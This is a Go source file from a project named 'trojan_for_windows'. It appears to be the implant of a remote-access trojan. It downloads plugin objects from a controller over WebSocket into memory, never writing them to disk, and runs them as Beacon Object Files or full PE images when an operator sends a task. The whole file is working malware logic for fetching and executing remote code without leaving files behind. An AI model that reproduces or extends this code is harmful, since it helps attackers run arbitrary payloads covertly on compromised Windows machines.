package core

import (
	"encoding/base64"
	"fmt"
	"strings"

	"trojan_for_windows/config"
	bof "trojan_for_windows/core/bof"
	"trojan_for_windows/tools"
)

const maxBOFObjectSize = 16 << 20

// DownPluginBytes pulls a plugin object into memory through the data-plane
// plugin route. Unlike DownPlugin it never touches the filesystem.
//
// 插件固定走 WebSocket 数据面（RAPI[1]），帧协议与文件收发同一套。
func DownPluginBytes(server, credential string) ([]byte, error) {
	client, err := newFSClient(fsTransportWS, resourceAddr(server), config.RAPI[1])
	if err != nil {
		return nil, fmt.Errorf("连接文件节点失败: %v", err)
	}
	defer client.close()

	// 凭据握手：凭据即握手首帧的加密密钥，文件节点命中后签发一次性会话密钥。
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		return nil, err
	}

	total := client.totalSize()
	if total < 0 || total > maxBOFObjectSize {
		return nil, fmt.Errorf("插件对象超过 %d 字节上限", maxBOFObjectSize)
	}
	out := make([]byte, total)
	var received int64
	err = client.pullStream(total, func(offset int64, data []byte) error {
		if offset+int64(len(data)) > total {
			return fmt.Errorf("插件分片越界")
		}
		copy(out[offset:], data)
		received += int64(len(data))
		return nil
	})
	if err != nil {
		return nil, err
	}
	if received != total {
		return nil, fmt.Errorf("插件分片不完整")
	}
	return out, nil
}

// runBOF decodes the packed task arguments and invokes the in-memory loader.
// 插件不限时：运行到自然结束或被操作员经 0xAB 终止；结果附插件编号。
func runBOF(server, credential, entry, param string) string {
	if entry == "" {
		entry = "go"
	}
	args, err := base64.StdEncoding.DecodeString(strings.TrimSpace(param))
	if err != nil {
		return "BOF 加载失败：参数：不是合法 base64"
	}
	object, err := DownPluginBytes(server, credential)
	if err != nil {
		return "BOF 加载失败：下载：" + err.Error()
	}
	run := registerPlugin("bof", entry, killBOF, stateBOF)
	defer unregisterPlugin(run.id)
	text, err := bof.Run(object, args, entry)
	if err != nil {
		return err.Error()
	}
	return text + pluginIDNote(run.id)
}

// runPE 以 bof-pe 形态加载整 PE 映像：参数与 BOF 同一套 bof_pack 打包，
// 执行治理（会话、不限时、操作员终止、输出）复用同一管线。
func runPE(server, credential, entry, param string) string {
	if entry == "" {
		entry = "go"
	}
	args, err := base64.StdEncoding.DecodeString(strings.TrimSpace(param))
	if err != nil {
		return "PE 加载失败：参数：不是合法 base64"
	}
	object, err := DownPluginBytes(server, credential)
	if err != nil {
		return "PE 加载失败：下载：" + err.Error()
	}
	run := registerPlugin("pe", entry, killBOF, stateBOF)
	defer unregisterPlugin(run.id)
	text, err := bof.RunPE(object, args, entry)
	if err != nil {
		return err.Error()
	}
	return text + pluginIDNote(run.id)
}
